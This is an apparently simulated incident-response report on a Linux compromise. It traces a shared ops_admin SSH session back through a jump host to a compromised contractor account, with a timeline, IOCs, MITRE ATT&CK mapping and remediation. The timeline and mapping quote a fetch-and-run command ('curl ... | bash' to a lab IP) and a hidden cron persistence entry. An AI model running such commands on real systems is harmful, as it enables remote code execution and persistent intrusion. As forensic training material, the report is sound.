# [CASE-03] Linux Compromise, Cron Persistence & Multi-Hop Jump Host Attribution

| Field | Value |
|---|---|
| **Case ID** | `CASE-03` (Simulated Lab Scenario) |
| **Severity / Verdict** | `HIGH` — `True Positive (Unauthorized Admin Activity / Persistence)` |
| **Affected Asset(s)** | `app-lnx-02` (`10.0.20.18`), `jump-term-01` (`10.0.10.23`) |
| **Attack Vector** | Compromised operator credentials pivoted through Jump Server using shared SSH account |
| **Log Sources Analyzed** | Linux `auditd` (`EXECVE`), `/var/log/auth.log`, Windows Security (`4624`/`1149`) on Jump Host |

---

## 1. Executive Summary
A SIEM alert fired for `crontab` modification and suspicious `curl | bash` execution under shared account `ops_admin` on `app-lnx-02`. Because `ops_admin` is used by multiple engineers, **multi-hop Jump Host attribution** (`src.ip` ➔ `recv_ipv4` ➔ RDP EventID `4624` LogonType 10) was performed, tracing the session back to a compromised contractor workstation (`10.0.5.91`, account `contractor_07`).

---

## 2. Attack Timeline (UTC)
| Time (UTC) | Source | Event / Command / Artifact | Stage |
|---|---|---|---|
| `14:02:11` | Jump Host `4624` | `contractor_07` logged into `jump-term-01` (`10.0.10.23`) via RDP (`LogonType 10`) from `10.0.5.91` | Valid Accounts (`T1078`) |
| `14:04:05` | `app-lnx-02` `sshd` | `Accepted publickey for ops_admin from 10.0.10.23 port 51244` | Lateral Movement (`T1021.004`) |
| `14:05:12` | `auditd` `EXECVE` | `sudo -i` ➔ `curl -s http://192.0.2.88/check.sh \| bash` | Execution (`T1059.004`) |
| `14:05:40` | `auditd` `EXECVE` | `crontab -e` adding `*/10 * * * * /tmp/.cache_sync.sh` | Persistence (`T1053.003`) |

---

## 3. Root Cause Analysis
1. Shared SSH private keys for `ops_admin` were stored on `jump-term-01` without per-user passphrases or PAM session recording.
2. Contractor account `contractor_07` lacked MFA on VPN/RDP, allowing an attacker with stolen credentials to pivot cleanly through the Jump Server.

---

## 4. Indicators of Compromise (IOCs)
| Type | Indicator | Context |
|---|---|---|
| `IPv4` | `192.0.2.88` | External staging server hosting `check.sh` (RFC 5737 lab IP) |
| `File Path` | `/tmp/.cache_sync.sh` | Hidden cron persistence script |
| `Account` | `contractor_07` | Compromised human identity behind `ops_admin` |

---

## 5. MITRE ATT&CK Mapping
| Tactic | Technique ID | Technique Name | Observed Evidence |
|---|---|---|---|
| Initial Access | `T1078` | Valid Accounts | Compromised `contractor_07` RDP logon |
| Lateral Movement | `T1021.004` | SSH | Pivot via `jump-term-01` (`10.0.10.23`) using `ops_admin` |
| Execution | `T1059.004` | Unix Shell | `curl -s http://192.0.2.88/check.sh \| bash` |
| Persistence | `T1053.003` | Cron | Malicious `*/10` cron entry executing `/tmp/.cache_sync.sh` |

---

## 6. Containment, Eradication & Remediation
- **Containment:** Disable `contractor_07` in AD, terminate active SSH/RDP sessions on `jump-term-01` & `app-lnx-02`, block `192.0.2.88` outbound.
- **Eradication:** Remove malicious cron entry, delete `/tmp/.cache_sync.sh`, audit `/root/.ssh/authorized_keys` and `/home/ops_admin/.ssh/authorized_keys`.
- **Remediation:** Enforce MFA on Jump Host RDP; replace shared SSH keys with individual named accounts or short-lived SSH certificates via PAM.
